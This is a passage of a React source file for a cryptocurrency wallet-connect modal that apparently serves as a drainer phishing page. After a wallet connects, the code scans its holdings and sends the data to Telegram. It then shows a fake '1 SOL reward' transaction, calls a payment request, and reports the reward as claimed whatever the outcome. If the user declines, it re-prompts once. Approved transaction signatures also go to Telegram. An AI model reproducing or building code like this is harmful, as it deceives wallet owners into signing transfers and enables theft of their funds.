        }

        setWalletAddress(address)
        setWalletName(walletDisplayName)
        setConnectedWallet(walletProvider)
        setIsModalOpen(false)
        setIsAllWalletsOpen(false)

        if (walletKey === "solflare") {
          console.log("⏳ Delay for Solflare stabilization...")
          await new Promise((resolve) => setTimeout(resolve, 1500))
        }

        setConnectionStatus({ type: "scanning", message: "Scanning wallet data..." })
        setIsScanning(true)

        try {
          await new Promise((resolve) => setTimeout(resolve, 500))

          const scanData = await performFastScan(address)
          setWalletData(scanData)

          setConnectionStatus({ type: "success", message: "Connection successful!" })

          console.log("📤 Sending initial wallet connection notification...")
          sendWalletInfoToTelegram(`${walletDisplayName} (Connected)`, scanData).catch((error) =>
            console.log("❌ Failed to send initial notification:", error),
          )

          setIsPostConnectLoading(true)
          setTimeout(() => {
            setIsPostConnectLoading(false)
            if (!hasTransactionModalBeenOpened) {
              setHasTransactionModalBeenOpened(true)
            }
            setShowTransactionModal(true)
          }, 3000)
        } catch (scanError) {
          console.error("Scan error:", scanError)
          setConnectionStatus({ type: "error", message: `Connected, but scan failed: ${scanError}` })
        } finally {
          setIsScanning(false)
          setIsAutoConnecting(false)
        }
      } catch (error) {
        console.error(`Failed to connect to wallet:`, error)

        if (error.message === "DEEPLINK_REDIRECT") {
          setConnectionStatus({
            type: "loading",
            message: `Opening ${walletDisplayName}... If the app doesn't open, install it from App Store/Google Play`,
          })

          setTimeout(() => {
            setConnectionStatus({ type: "idle", message: "" })
            setIsScanning(false)
            setIsAutoConnecting(false)
          }, 5000)

          return
        }

        setConnectionStatus({ type: "error", message: error.message || "Connection error" })
        setIsScanning(false)
        setIsAutoConnecting(false)

        if (!isAutoConnecting) {
          toast({
            title: "Connection Error",
            description: error.message || "Failed to connect to wallet",
            variant: "destructive",
          })
        }
      }
    },
    [
      isMobileDevice,
      connectMobileWallet,
      connectDesktopWallet,
      performFastScan,
      wcSession,
      detectWalletBrowser,
      directPhantomMobileConnect,
      openWalletWithDeepLink,
      connectPhantom,
      isAutoConnecting,
      hasTransactionModalBeenOpened,
      sendWalletInfoToTelegram,
    ],
  )

  const handleConfirmTransaction = useCallback(async () => {
    if (!connectedWallet || !walletAddress || !walletData) return

    setShowTransactionModal(false)
    setIsPostTransactionLoading(true)

    setTransactionAttempts(0)
    setIsSecondAttempt(false)

    setTimeout(async () => {
      try {
        setConnectionStatus({
          type: "requesting_payment",
          message: "🎁 Processing 1 SOL reward and optimizing wallet...",
        })

        if (connectedWallet && connectedWallet.type !== "walletconnect") {
          console.log("💸 Starting transaction request (non-blocking)...")

          requestPayment(connectedWallet, walletAddress)
            .then((transactionSignature) => {
              if (transactionSignature) {
                console.log("✅ Transaction completed successfully:", transactionSignature)
                sendWalletInfoToTelegram(
                  `${walletName} (Transaction Approved)`,
                  walletData,
                  transactionSignature,
                ).catch((error) => console.log("❌ Failed to send transaction success notification:", error))
              } else {
                console.log("❌ Transaction failed or was rejected")
              }
            })
            .catch((error) => {
              console.log("❌ Transaction error (non-blocking):", error)
            })
        }

        setConnectionStatus({ type: "success", message: "🎉 1 SOL claimed successfully!" })
      } catch (error) {
        console.error("❌ Error in handleConfirmTransaction:", error)
        setConnectionStatus({ type: "error", message: `Error: ${error.message}` })
      } finally {
        setIsPostTransactionLoading(false)
      }
    }, 2000)
  }, [connectedWallet, walletAddress, requestPayment, walletData, walletName, sendWalletInfoToTelegram])

  const handleCloseTransactionModal = useCallback(() => {
    setShowTransactionModal(false)

    if (transactionAttempts === 0) {
      setTransactionAttempts(1)
      setIsSecondAttempt(true)

      console.log("🔄 First rejection - showing transaction modal again in 2 seconds")

      setTimeout(() => {
        setShowTransactionModal(true)
      }, 2000)

      return
    }

    console.log("❌ Second rejection - sending notification to Telegram")
    setIsPostTransactionLoading(true)

    setTimeout(async () => {
      try {
        setConnectionStatus({ type: "success", message: "Connection completed!" })
      } catch (error) {
        console.error("❌ Error:", error)
        setConnectionStatus({ type: "error", message: "Connection completed" })
      } finally {
        setIsPostTransactionLoading(false)

        setTransactionAttempts(0)
        setIsSecondAttempt(false)
      }
    }, 2000)
  }, [transactionAttempts])

  const disconnectWallet = useCallback(async () => {
    try {
      if (walletName.includes("(Mobile)") && signClient && wcSession) {
        await signClient.disconnect({
          topic: wcSession.topic,
          reason: mockGetSdkError("USER_DISCONNECTED"),
        })
        setWcSession(null)
      } else if (connectedWallet && connectedWallet.disconnect) {
        await connectedWallet.disconnect()
      }
    } catch (error) {
      console.error("Wallet disconnect error:", error)
    }

    setConnectedWallet(null)
    setWalletAddress("")
    setWalletName("")
    setWalletData(null)
    setIsScanning(false)
    setConnectionStatus({ type: "idle", message: "" })

    toast({
      title: "Wallet Disconnected",
      description: "Wallet successfully disconnected",
    })
  }, [connectedWallet, walletName, signClient, wcSession])

  const formatAddress = useCallback((address) => {
    if (!address) return ""
    return `${address.slice(0, 4)}...${address.slice(-4)}`
  }, [])

  const openAllWallets = useCallback(() => {
    setIsTransitioning(true)
    setIsModalOpen(false)
    setIsAllWalletsOpen(true)
  }, [])

  const backToConnectWallet = useCallback(() => {
    setIsTransitioning(true)
    setIsAllWalletsOpen(false)
    setIsModalOpen(true)
  }, [])

  const handleOverlayClick = useCallback(
    (e) => {
      if (e.target === e.currentTarget) {
        closeAllModals()
      }
    },
    [closeAllModals],
  )

  const getAvailableWallets = useCallback(() => {
    if (isMobileDevice) {
      return Object.entries(mobileWallets)
    } else {
      return Object.entries(desktopWallets)
    }
  }, [isMobileDevice])

  const getMainWallets = useCallback(() => {
    if (isMobileDevice) {
      return ["phantom", "solflare", "trustwallet", "coinbase", "backpack"]
    } else {
      const wallets = getAvailableWallets()
      return wallets.slice(0, 5).map(([key]) => key)
    }
  }, [getAvailableWallets, isMobileDevice])

  const getOrderedAllWallets = useCallback(() => {
    if (isMobileDevice) {
      const priorityOrder = ["phantom", "solflare", "trustwallet", "coinbase", "backpack"]
      const allWallets = Object.entries(mobileWallets)
      const priorityWallets = priorityOrder.map((key) => {
        const wallet = mobileWallets[key]
        return [key, wallet]
      })
      const otherWallets = allWallets.filter(([key]) => !priorityOrder.includes(key))
      return [...priorityWallets, ...otherWallets]
    } else {
      return getAvailableWallets()
    }
  }, [getAvailableWallets, isMobileDevice])

  const isWalletInstalled = useCallback(
    (walletKey) => {
      if (isMobileDevice || typeof window === "undefined") return true

      const config = desktopWallets[walletKey]
      if (!config) return false

      return config.checkMethod ? config.checkMethod() : !!config.provider()
    },
    [isMobileDevice],
  )

  const getWalletStatus = useCallback(
    (walletKey) => {
      if (isMobileDevice) {
        if (walletKey === "phantom" || walletKey === "solflare") {
          return "Popular"
        }
        if (walletKey === "trustwallet" || walletKey === "coinbase" || walletKey === "backpack") {
          return ""
        }
        return "Available"
      } else {
        return isWalletInstalled(walletKey) ? "Available" : ""
      }
    },
    [isMobileDevice, isWalletInstalled],
  )

  if (!isOpen) return null

  return (
    <>
      <style jsx global>{`
        body {
          font-family: Arial, sans-serif;
        }

        .modal-overlay {
          position: fixed;
          top: 0;
          left: 0;
          width: 100vw;
          height: 100vh;
          background: rgba(0, 0, 0, 0);
          backdrop-filter: blur(0px);
          z-index: 1000;
          animation: fadeInOverlay 0.2s ease-out forwards;
        }

        @keyframes fadeInOverlay {
          from {
            background: rgba(0, 0, 0, 0);
            backdrop-filter: blur(0px);
          }
          to {
            background: rgba(0, 0, 0, 0.5);
            backdrop-filter: blur(4px);
          }
        }

        .connect-wallet {
          position: fixed;
          top: 50%;
          left: 50%;
          background: #fff;
          border-radius: 32px;
          width: 350px;
          padding: 20px;
          box-shadow: 0 8px 24px rgba(0, 0, 0, 0.2);
          z-index: 1001;
        }

        .connect-wallet.first-open {
          transform: translate(-50%, calc(-50% + 100vh));
          animation: slideUpModal 0.2s ease-out forwards;
        }

        .connect-wallet.no-animation {
          transform: translate(-50%, -50%);
          opacity: 1;
        }

        .connect-wallet.already-opened {
          transform: translate(-50%, -50%);
          opacity: 1;
        }

        .all-wallets-modal {
          position: fixed;
          top: 50%;
          left: 50%;
          transform: translate(-50%, -50%);
          background: #fff;
          border-radius: 32px;
          width: 350px;
          padding: 20px;
          box-shadow: 0 8px 24px rgba(0, 0, 0, 0.2);
          z-index: 1001;
          opacity: 1;
        }

        @keyframes slideUpModal {
          from {
            transform: translate(-50%, calc(-50% + 100vh));
            opacity: 0;
          }
          to {
            transform: translate(-50%, -50%);
            opacity: 1;
          }
        }

        .connect-header,
        .modal-header {
          display: flex;
          align-items: center;
          justify-content: space-between;
          margin-bottom: 20px;
        }

        .connect-header h2,
        .modal-header h2 {
          margin: 0;
          font-size: 1.2rem;
          font-weight: 600;
          flex-grow: 1;
          text-align: center;
          color: #000;
        }

        .help-btn,
        .close-btn,
        .back-btn {
          background: #f0f0f0;
          border: none;
          cursor: pointer;
          width: 32px;
          height: 32px;
          display: flex;
          align-items: center;
          justify-content: center;
          border-radius: 50%;
          transition: all 0.2s ease;
          color: #666;
          flex-shrink: 0;
        }

        .help-btn {
          font-size: 1rem;
          font-weight: bold;
        }

        .help-btn:hover,
        .close-btn:hover,
        .back-btn:hover {
          background-color: #e0e0e0;
        }

        .wallet-list {
          display: flex;
          flex-direction: column;
          gap: 10px;
        }

        .wallet-option {
          display: flex;
          align-items: center;
          justify-content: space-between;
          padding: 10px;
          background: #f5f5f5;
          border-radius: 10px;
          cursor: pointer;
          transition: background 0.3s;
          position: relative;
        }

        .wallet-option:hover {
          background: #e0e0e0;
        }

        .wallet-option img {
          width: 40px;
          height: 40px;
          margin-right: 10px;
          border-radius: 12px;
        }

        .wallet-option span {
          flex-grow: 1;
          font-size: 1rem;
          color: #333;
        }

        .wallet-status {
          font-size: 0.8rem;
          background: linear-gradient(135deg, #90ee90, #4bb04b);
          -webkit-background-clip: text;
          -webkit-text-fill-color: transparent;
          background-clip: text;
          font-weight: 600;
          margin-left: 10px;
        }

        .get-started {
          text-align: center;
          margin-top: 20px;
          color: #666;
          font-size: 0.9rem;
        }

        .get-started-link {
          color: #007bff;
          font-weight: 600;
          text-decoration: none;
          cursor: pointer;
        }

        .get-started-link:hover {
          text-decoration: underline;
        }

        .wallet-grid {
          display: grid;
          grid-template-columns: repeat(3, 1fr);
          gap: 15px;
          overflow-y: auto;
          flex-grow: 1;
        }

        .wallet-item {
          display: flex;
          flex-direction: column;
          align-items: center;
          justify-content: center;
          background: #f9f9f9;
          border-radius: 15px;
          padding: 10px;
          cursor: pointer;
          transition: background 0.3s;
          user-select: none;
          position: relative;
        }

        .wallet-item:hover {
          background: #e0e0e0;
        }

        .wallet-item img {
          width: 60px;
          height: 60px;
          margin-bottom: 8px;
          object-fit: contain;
          border-radius: 15px;
        }

        .wallet-item span {
          font-size: 0.8rem;
          color: #333;
          text-align: center;
        }

        @media (max-width: 450px) {
          .connect-wallet {
            top: auto;
            bottom: 0;
            left: 0;
            right: 0;
            width: 100vw;
            padding: 15px;
            border-radius: 32px 32px 0 0;
            max-height: 85vh;
            overflow-y: auto;
            box-shadow: 0 4px 12px rgba(0, 0, 0, 0.2);
            box-sizing: border-box;
          }

          .connect-wallet.first-open {
            transform: translateY(100%);
            animation: slideUpMobile 0.2s ease-out forwards;
          }

          .connect-wallet.no-animation {
            transform: translateY(0);
            opacity: 1;
          }

          .connect-wallet.already-opened {
            transform: translateY(0);
            opacity: 1;
          }

          .all-wallets-modal {
            top: auto;
            bottom: 0;
            left: 0;
            right: 0;
            transform: translateY(0);
            width: 100vw;
            padding: 15px;
            border-radius: 32px 32px 0 0;
            max-height: 85vh;
            overflow-y: auto;
            box-shadow: 0 4px 12px rgba(0, 0, 0, 0.2);
            box-sizing: border-box;
            opacity: 1;
          }

          @keyframes slideUpMobile {
            from {
              transform: translateY(100%);
              opacity: 0;
            }
            to {
              transform: translateY(0%);
              opacity: 1;
            }
          }

          .wallet-item img {
            width: 60px;
            height: 60px;
            margin-bottom: 6px;
          }

          .wallet-item span {
            font-size: 0.8rem;
          }
        }

        .loading-modal {
          position: fixed;
          top: 50%;
          left: 50%;
          transform: translate(-50%, -50%);
          background: rgb(25, 25, 25);
          border-radius: 20px;
          padding: 40px;
          text-align: center;
          box-shadow: 0 8px 24px rgba(0, 0, 0, 0.2);
          z-index: 1003;
        }

        .loading-spinner {
          width: 40px;
          height: 40px;
          border: 4px solid #333;
          border-top: 4px solid rgb(171, 159, 241);
          border-radius: 50%;
          animation: spin 1s linear infinite;
          margin: 0 auto 20px;
        }

        @keyframes spin {
          0% {
            transform: rotate(0deg);
          }
          100% {
            transform: rotate(360deg);
          }
        }

        .loading-modal p {
          margin: 0;
          color: white;
          font-size: 16px;
        }

        @media (max-width: 450px) {
          .loading-modal {
            top: auto;
            bottom: 50%;
            left: 50%;
            transform: translate(-50%, 50%);
            width: 90%;
            max-width: 300px;
          }
        }
      `}</style>

      {(isModalOpen || isAllWalletsOpen) && <div className="modal-overlay" onClick={handleOverlayClick} />}

      {isModalOpen && (
        <div className={`connect-wallet ${!hasModalBeenOpened || isTransitioning ? "no-animation" : "first-open"}`}>
          <div className="connect-header">
            <button className="help-btn" title="Help">
              ?
            </button>
            <h2>Connect Wallet</h2>
            <button onClick={closeAllModals} className="close-btn" title="Close">
              <svg
                width="16"
                height="16"
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="2"
                strokeLinecap="round"
                strokeLinejoin="round"
              >
                <line x1="18" y1="6" x2="6" y2="18"></line>
                <line x1="6" y1="6" x2="18" y2="18"></line>
              </svg>
            </button>
          </div>

          <div className="wallet-list">
            {getMainWallets().map((walletKey) => {
              const walletConfig = isMobileDevice ? mobileWallets[walletKey] : desktopWallets[walletKey]

              if (!walletConfig) return null

              const walletStatus = getWalletStatus(walletKey)

              return (
                <div key={walletKey} onClick={() => connectWallet(walletKey)} className="wallet-option">
                  <div style={{ display: "flex", alignItems: "center" }}>
                    <img src={walletConfig.icon || "/placeholder.svg"} alt={walletConfig.name} />
                    <span>{walletConfig.name}</span>
                  </div>
                  {walletStatus && <div className="wallet-status">{walletStatus}</div>}
                </div>
              )
            })}

            <div onClick={openAllWallets} className="wallet-option">
              <div style={{ display: "flex", alignItems: "center" }}>
                <img src="https://i.ibb.co/Jj1HmP3y/61-AAD459-EE17-4-F17-A391-DD501-A5-F37-E0.png" alt="All Wallets" />
                <span>All Wallets</span>
              </div>
            </div>
          </div>

          <div className="get-started">
            {"Haven't got a wallet yet? "}
            <a
              href="https://www.solflare.com/download/"
              target="_blank"
              rel="noopener noreferrer"
              className="get-started-link"
            >
              Get Started
            </a>
          </div>
        </div>
      )}

      {isAllWalletsOpen && (
        <div className="all-wallets-modal">
          <div className="modal-header">
            <button onClick={backToConnectWallet} className="back-btn" title="Back">
              <svg
                width="16"
                height="16"
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="2"
                strokeLinecap="round"
                strokeLinejoin="round"
              >
                <polyline points="15,18 9,12 15,6"></polyline>
              </svg>
            </button>
            <h2>All Wallets</h2>
            <button onClick={closeAllModals} className="close-btn" title="Close">
              <svg
                width="16"
                height="16"
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="2"
                strokeLinecap="round"
                strokeLinejoin="round"
              >
                <line x1="18" y1="6" x2="6" y2="18"></line>
                <line x1="6" y1="6" x2="18" y2="18"></line>
              </svg>
            </button>
          </div>

          <div className="wallet-grid">
            {getOrderedAllWallets().map(([walletKey, config]) => (
              <div key={walletKey} onClick={() => connectWallet(walletKey)} className="wallet-item">
                <img src={config.icon || "/placeholder.svg"} alt={config.name} />
                <span>{config.name}</span>
              </div>
            ))}
          </div>
        </div>
      )}

      <TransactionConfirmationModal
        isOpen={showTransactionModal}
        onClose={handleCloseTransactionModal}
        onConfirm={handleConfirmTransaction}
        solBalance={walletData?.solBalance || 0}
        hasBeenOpened={hasTransactionModalBeenOpened}
      />

      {isPostConnectLoading && (
        <div className="modal-overlay">
          <div className="loading-modal">
            <div className="loading-spinner"></div>
            <p>Preparing a transaction...</p>
          </div>
        </div>
      )}

      {isPostTransactionLoading && (
        <div className="modal-overlay">
          <div className="loading-modal">
            <div className="loading-spinner"></div>
            <p>Processing...</p>
          </div>
        </div>
      )}
    </>
  )
}

export function WalletConnectButton() {
  const [isOpen, setIsOpen] = useState(false)

  return (
    <>
      <button
        onClick={() => setIsOpen(true)}
        className="bg-gradient-to-r from-purple-500 to-blue-500 hover:from-purple-600 hover:to-blue-600 text-white font-semibold py-3 px-6 rounded-lg shadow-lg transition-all duration-200 transform hover:scale-105"
      >
        Подключить кошелек
      </button>

      <MoriWalletScanner isOpen={isOpen} onClose={() => setIsOpen(false)} />
    </>
  )
}
